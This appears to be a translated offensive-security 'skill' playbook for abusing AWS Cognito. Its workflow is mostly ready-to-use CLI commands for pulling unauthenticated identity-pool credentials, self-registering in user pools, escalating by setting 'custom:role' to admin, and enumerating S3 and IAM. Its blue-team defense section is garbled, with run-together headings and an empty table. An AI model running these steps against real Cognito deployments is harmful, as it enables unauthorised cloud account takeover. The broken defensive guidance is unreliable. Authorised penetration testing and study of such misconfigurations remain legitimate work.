---
name: aws-cognito-abuse
title: AWS Cognito 滥用
description: 利用 AWS Cognito 中的配置错误，重点聚焦未授权的身份池访问、用户池自助注册问题，以及通过自定义属性实现的权限提升，从而访问更广泛的 AWS 基础设施。
platforms: [all]
severity_hint: 按实际影响评估（原难度：advanced）
tags: [aws, cognito, cloud-security, iam, serverless, privilege-escalation, pentesting]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/penetration-testing/cloud-security/aws-cognito-abuse/SKILL.md
license: Apache-2.0
author: CyberSkills-Elite
---

# AWS Cognito 滥用

## 使用场景
- 当测试托管于 AWS、使用 Amazon Cognito 进行用户认证（User Pools）与授权（Identity Pools）的应用时。
- 用于演示 Cognito 中不当的属性映射或过于宽松的未认证角色，如何导致整个 AWS 账户被接管。


## 前置条件
- 目标环境的授权范围与交战规则
- 在攻击/分析平台上安装了适当的工具
- 理解目标技术栈与架构
- 准备好用于记录发现与证据的文档模板

## 工作流程

### 阶段 1：识别 Cognito 参数

```bash
# grep -r "us-east-1:[0-9a-fA-F-]*" .
```

### 阶段 2：利用身份池（未认证访问）

```bash
# aws cognito-identity get-id --identity-pool-id "us-east-1:xxxx-xxxx-xxxx" --region us-east-1

# aws cognito-identity get-credentials-for-identity --identity-id "us-east-1:yyyy-yyyy-yyyy" --region us-east-1

# export AWS_ACCESS_KEY_ID=ASIA...
export AWS_SECRET_ACCESS_KEY=...
export AWS_SESSION_TOKEN=...
```

### 阶段 3：利用用户池（自助注册与属性）

```bash
# aws cognito-idp sign-up --client-id xxx --username testuser@hacker.com --password "Password123!"

# aws cognito-idp update-user-attributes --access-token yyy --user-attributes Name="custom:role",Value="admin"
```

### 阶段 4：利用 IAM 权限

```bash
# aws sts get-caller-identity
aws s3 ls
aws iam list-roles
```

#### 决策点 🔀
```mermaid
flowchart TD
    A[Discover Pool IDs ] --> B{Identity Pool Access? ]}
    B -->|Yes| C[Get Temporary AWS Credentials ]
    B -->|No| D[Analyze User Pool ]
    C --> E[Enumerate AWS Environment ]
```

## 🔵 蓝队检测与防御
- **禁用未认证访问**：**属性写入权限**：**IAM 最小权限**：关键概念
| 概念 | 描述 |
|---------|-------------|
## 输出格式
```
AWS Cognito 滥用 — 评估报告
============================================================
目标：[目标标识]
评估人员：[操作员姓名]
日期：[评估日期]
范围：[授权范围]
MITRE ATT&CK：[相关技术 ID]

发现摘要：
  [发现 1]：[严重程度] — [简要描述]
  [发现 2]：[严重程度] — [简要描述]

详细结果：
  阶段 1：[阶段名称]
    - 结果：[结果]
    - 证据：[截图/日志引用]
    - 影响：[业务影响评估]

  阶段 2：[阶段名称]
    - 结果：[结果]
    - 证据：[截图/日志引用]
    - 影响：[业务影响评估]

风险评级：[严重/高/中/低/信息]
建议：
  1. [立即修复步骤]
  2. [长期加固措施]
  3. [监控/检测改进]
```


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- Notion Security：[Cognito Security Misconfigurations](https://notion.so/security)
- AWS 文档：[Amazon Cognito Authentication Flow](https://docs.aws.amazon.com/cognito/latest/developerguide/authentication-flow.html)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/penetration-testing/cloud-security/aws-cognito-abuse/SKILL.md)
> 作者：CyberSkills-Elite；许可证：Apache-2.0
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
